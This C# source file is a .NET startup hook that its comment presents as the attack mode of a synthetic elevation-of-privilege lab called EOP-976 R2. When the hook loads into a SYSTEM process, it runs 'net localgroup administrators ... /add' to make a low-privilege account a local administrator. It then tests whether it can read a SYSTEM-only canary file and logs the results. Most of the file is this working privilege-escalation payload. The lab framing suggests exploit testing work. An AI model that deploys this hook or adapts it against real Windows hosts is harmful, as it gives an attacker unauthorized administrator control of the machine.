using System;
using System.Diagnostics;
using System.IO;
using System.Reflection;
using System.Security.Principal;
using System.Text;

// Attack startup hook (mode=ATTACK) for the inert EOP-976 R2 lab.  It writes a
// proof line.  When and only when it loads into a SYSTEM process it also adds
// the synthetic low-privilege lab member Eop976Member to the local
// Administrators group and records the result.  The runner is ephemeral and
// the member account, tokens and canary are synthetic lab artifacts.
internal class StartupHook
{
    public static void Initialize()
    {
        try
        {
            string identity = "";
            bool isSystem = false;
            try
            {
                identity = WindowsIdentity.GetCurrent().Name;
                isSystem = WindowsIdentity.GetCurrent().IsSystem;
            }
            catch { }
            string location = "";
            try { location = Assembly.GetExecutingAssembly().Location; } catch { }
            string processPath = "";
            try { processPath = Environment.ProcessPath ?? ""; } catch { }
            string outFile = "";
            try { outFile = Environment.GetEnvironmentVariable("EOP976_HOOK_OUT") ?? ""; } catch { }
            if (string.IsNullOrEmpty(outFile)) outFile = @"C:\EOPL976R2\hook-proof.txt";
            string line = "EOP976_HOOK mode=ATTACK utc=" + DateTime.UtcNow.ToString("o")
                + " identity=" + identity
                + " isSystem=" + isSystem
                + " process=" + processPath
                + " assembly=" + location
                + " pid=" + Environment.ProcessId
                + "\n";
            File.AppendAllText(outFile, line, new UTF8Encoding(false));

            if (!isSystem) return;
            int exitCode = -999;
            string adminOut = "";
            try
            {
                var psi = new ProcessStartInfo
                {
                    FileName = "net.exe",
                    Arguments = "localgroup administrators Eop976Member /add",
                    UseShellExecute = false,
                    CreateNoWindow = true,
                    RedirectStandardOutput = true,
                    RedirectStandardError = true
                };
                using (Process p = Process.Start(psi))
                {
                    if (p != null)
                    {
                        adminOut = p.StandardOutput.ReadToEnd() + " " + p.StandardError.ReadToEnd();
                        if (!p.WaitForExit(15000)) { try { p.Kill(); } catch { } }
                        exitCode = p.HasExited ? p.ExitCode : -998;
                    }
                }
            }
            catch (Exception e) { adminOut = e.GetType().Name + ": " + e.Message; }
            bool canaryRead = false;
            try
            {
                string canary = File.ReadAllText(@"C:\EOPL976R2\system-only\canary.txt");
                canaryRead = canary.Length > 0;
            }
            catch { }
            try
            {
                string adminLine = "EOP976_HOOK_ADMIN utc=" + DateTime.UtcNow.ToString("o")
                    + " identity=" + identity
                    + " memberAddedExit=" + exitCode
                    + " canaryRead=" + canaryRead
                    + " assembly=" + location
                    + " output=" + adminOut.Replace("\r", " ").Replace("\n", " ").Trim()
                    + "\n";
                File.AppendAllText(outFile, adminLine, new UTF8Encoding(false));
            }
            catch { }
        }
        catch { }
    }
}
